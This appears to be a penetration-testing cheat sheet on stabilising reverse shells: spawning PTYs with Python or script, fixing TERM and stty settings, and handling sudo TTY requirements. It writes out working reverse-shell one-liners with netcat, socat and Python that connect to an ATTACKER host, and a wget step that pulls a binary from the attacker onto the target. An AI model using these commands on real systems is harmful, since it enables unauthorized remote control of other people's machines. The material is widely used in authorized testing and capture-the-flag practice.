# Shell Stabilization

A raw reverse shell (`nc HOST 4444 -e /bin/bash` or a Bash `/dev/tcp` one-liner) is attached directly to a socket, not a terminal. Symptoms:

```text
no prompt or a broken prompt
arrow keys print ^[[A / ^[[D
Tab completion and command history do not work
Ctrl-C closes the whole connection instead of interrupting a command
Ctrl-Z does not suspend
vim/less/top/sudo fail with "must be run from a terminal" or TERM errors
```

The fix is to allocate a PTY (pseudo-terminal) and tell it the correct TERM/size settings.

## Check The Current Shell

```bash
tty
echo "$TERM"
ps -p $$ -o pid,ppid,comm,args
```

If `tty` prints `not a tty`, you are on a raw socket. Check available tools before choosing an upgrade path:

```bash
which python3 python perl ruby php socat script busybox nc ncat lua 2>/dev/null
```

## Python PTY Upgrade

Most Debian/Ubuntu/Kali/CTF images have Python. Spawn a PTY shell inside the existing connection:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

If `python3` is missing:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

Now press `Ctrl-Z` to suspend the client side (for example your `nc` session), then configure your local terminal and resume it:

```bash
stty raw -echo; fg
```

Press Enter once or twice to get a prompt. Then inside the remote shell:

```bash
export TERM=xterm
export SHELL=/bin/bash
stty rows 40 cols 120
clear
```

If `Ctrl-Z` does not suspend because the shell has no job control, use `socat` or `rlwrap` instead, or try `script` below.

## script Command

`script` allocates a PTY without Python. It is common on Linux targets and busybox images:

```bash
script -q /dev/null /bin/bash -i
script -qc /bin/bash /dev/null
script -q /dev/null /bin/sh -i
```

Then set `TERM`:

```bash
export TERM=xterm
clear
```

## socat Fully Interactive Shell

If `socat` is available on both sides, it gives the cleanest shell with PTY, stderr, signal handling, and terminal sanitization.

Listener on attacker:

```bash
socat file:`tty`,raw,echo=0 tcp-listen:4444
```

Reverse shell from target:

```bash
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444
```

If `socat` is missing on the target, upload a static binary or use Python PTY. A pure-Python reverse PTY one-liner:

```bash
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
```

Run a listener first with `nc -lvnp 4444` or `socat` as above.

## rlwrap For Line Editing

`rlwrap` gives history and arrow keys over netcat without a full PTY upgrade:

```bash
rlwrap nc -lvnp 4444
```

Inside the shell, `script` or Python PTY may still be needed for programs that require a TTY (`sudo`, `top`, `vim`).

## Fixing Terminal Weirdness

### TERM Errors

`clear` says `terminals database is inaccessible` or `TERM environment variable not set`:

```bash
export TERM=xterm
export TERM=xterm-256color
export TERM=linux
```

If `clear` still fails, reset with:

```bash
printf '\033c'
reset
```

### Backspace And Arrow Keys Garbage

If backspace prints `^?` or arrows print escape codes after `stty raw -echo; fg`, run inside the remote shell:

```bash
stty sane
export TERM=xterm
stty erase '^?'
```

If the terminal is completely broken after a bad `stty`, close the connection or kill the shell and reconnect. Locally run `stty sane; reset`.

### Wrong Window Size

Wrapping and `vim`/`top` layout issues are usually size mismatches. Set the size manually:

```bash
stty rows 40 cols 120
```

Read your local size (in another terminal) with:

```bash
stty size
```

Then run `clear` or `Ctrl-L`.

## sudo And TTY Requirements

`sudo` may refuse to read a password without a TTY. Options:

```bash
# Upgrade to a PTY first, then run sudo normally
python3 -c 'import pty; pty.spawn("/bin/bash")'
sudo -l

# If you already know the password and sudo accepts -S
echo 'PASSWORD' | sudo -S -l

# Run sudo inside a fresh pty with script
script -qec 'sudo id' /dev/null
```

`sudo -S` fails if the entry requires a TTY (`requiretty` in sudoers); the PTY upgrade or `script -qec` is the fix.

## No Python Or socat Available

Try any of these:

```bash
script -q /dev/null /bin/sh -i
busybox script -q /dev/null /bin/sh -i
# Upload a static busybox/socat binary from your machine:
# attacker: python3 -m http.server 8000
# target:   wget http://ATTACKER:8000/socat -O /tmp/socat && chmod +x /tmp/socat
```

Other interpreters that can spawn a PTY or run a shell with `exec`:

```bash
ruby -e 'exec "/bin/bash"'
php -r 'system("/bin/bash");'
```

These do not allocate a PTY by themselves; combine with `script` or upload `socat`/`busybox` if a real TTY is required.

## Shell Upgrade Checklist

1. Check `tty`, `$TERM`, and available (`python3`, `script`, `socat`, `busybox`).
2. Spawn a PTY (`python3 -c 'import pty; pty.spawn("/bin/bash")'` or `script`).
3. Suspend the client (`Ctrl-Z`), run `stty raw -echo; fg` locally.
4. Export `TERM`, set `stty rows/cols`, and `clear`.
5. Test arrows, Tab, history, `Ctrl-C`, and `Ctrl-Z`.
6. Use `rlwrap` when a full PTY is not possible.
7. For `sudo`, upgrade to a PTY or use `echo PASSWORD | sudo -S` / `script -qec`.

## References

- [HackTricks: Shell Stabilization](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/shells/full-ttys.html)
- [PayloadsAllTheThings: Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Miscellaneous#reverse-shell-cheatsheet)
- [socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [rlwrap](https://github.com/hanslub42/rlwrap)
